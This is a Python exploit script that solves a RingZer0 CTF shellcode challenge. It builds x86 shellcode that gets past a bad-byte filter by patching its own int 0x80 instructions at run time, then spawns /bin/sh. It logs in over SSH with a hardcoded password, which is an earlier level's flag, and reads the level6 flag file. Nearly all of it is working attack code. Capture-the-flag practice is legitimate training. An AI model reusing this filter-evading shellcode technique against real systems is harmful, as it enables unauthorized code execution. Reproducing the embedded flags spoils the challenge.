#!/usr/bin/env python3
import re
import subprocess
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10127
USER = "level6"
PASSWORD = "FLAG-5ieX3wF1IQ1nZR3X7813I56AZw"
FLAG_RE = re.compile(rb"FLAG-[A-Za-z0-9_{}@!#$%^&*().,+=:/?<>~-]+")
BAD = set(bytes.fromhex("0a0d2fff0f0568")) | set(range(0x40, 0x82))


def asm(source: str) -> bytes:
    return subprocess.check_output(
        [
            "python3",
            "-c",
            "from pwn import *; import sys; context.arch='amd64'; sys.stdout.buffer.write(asm(sys.stdin.read()))",
        ],
        input=source.encode(),
    )


def build_payload() -> bytes:
    stage = asm(
        """
        xor eax, eax
        mov al, 0xc0
        xor ebx, ebx
        xor ecx, ecx
        mov ch, 0x10
        xor edx, edx
        mov dl, 7
        mov esi, edx
        add esi, 0x1b
        mov edi, ebx
        mov ebp, ebx
        .byte 0xcd, 0x82

        mov edi, eax
        xor eax, eax
        mov al, 3
        xor ebx, ebx
        mov ecx, edi
        mov dl, 8
        .byte 0xcd, 0x82

        mov ebx, edi
        mov eax, edi
        add edi, 8
        stosd
        xor eax, eax
        stosd
        mov ecx, ebx
        add ecx, 8
        xor edx, edx
        xor eax, eax
        mov al, 11
        .byte 0xcd, 0x82
        """
    )
    targets = [i for i in range(len(stage) - 1) if stage[i] == 0xCD and stage[i + 1] == 0x82]
    if len(targets) != 3:
        raise RuntimeError(f"unexpected int slots: {targets}")

    # call+0 leaves the patcher address on the stack; mov eax,[rsp] gives a low 32-bit
    # code pointer, enough for the runner's mmap region. Each 0x82 is decremented twice.
    ops = []
    patcher_prefix = b"\xe8\x00\x00\x00\x00" + b"\x8b\x04\x24" + b"\x90"
    patcher_len = len(patcher_prefix) + len(targets) * 7
    prev = 0
    for target in targets:
        absolute = patcher_len + target + 1 - 5
        delta = absolute - prev
        if not 0 <= delta <= 0x3F:
            raise RuntimeError(f"bad delta {delta}")
        ops.extend([0x83, 0xC0, delta, 0xFE, 0x08, 0xFE, 0x08])
        prev = absolute
    payload = patcher_prefix + bytes(ops) + stage
    hits = sorted(set(payload) & BAD)
    print(f"len={len(payload)} bad_hits={[hex(x) for x in hits]} hex={payload.hex()}")
    if hits or len(payload) > 90:
        raise RuntimeError("payload violates filter")
    return payload


def read_for(chan, seconds: float) -> bytes:
    deadline = time.time() + seconds
    out = b""
    while time.time() < deadline:
        if chan.recv_ready():
            chunk = chan.recv(4096)
            if not chunk:
                break
            out += chunk
        else:
            time.sleep(0.05)
    return out


def run_payload(shellcode: bytes, marker: str = "END-L6") -> bytes:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        PORT,
        USER,
        PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=10,
        banner_timeout=10,
        auth_timeout=10,
    )
    chan = client.invoke_shell(width=120, height=40)
    chan.settimeout(0.0)
    out = read_for(chan, 4.0)
    escaped = b"".join(f"\\x{x:02x}".encode() for x in shellcode)
    chan.send(escaped + b"\n")
    time.sleep(0.2)
    chan.send(b"/bin/sh\x00")
    time.sleep(0.5)
    chan.send(f"cat /home/level6/level6.flag; echo {marker}\n".encode())
    out += read_for(chan, 8.0)
    client.close()
    return out


def main() -> None:
    payload = build_payload()
    out = run_payload(payload)
    print(out.decode("latin-1", errors="replace"))
    match = FLAG_RE.search(out)
    if not match:
        raise RuntimeError("no level6 flag")
    print(f"LEVEL6_FLAG={match.group(0).decode()}")


if __name__ == "__main__":
    main()
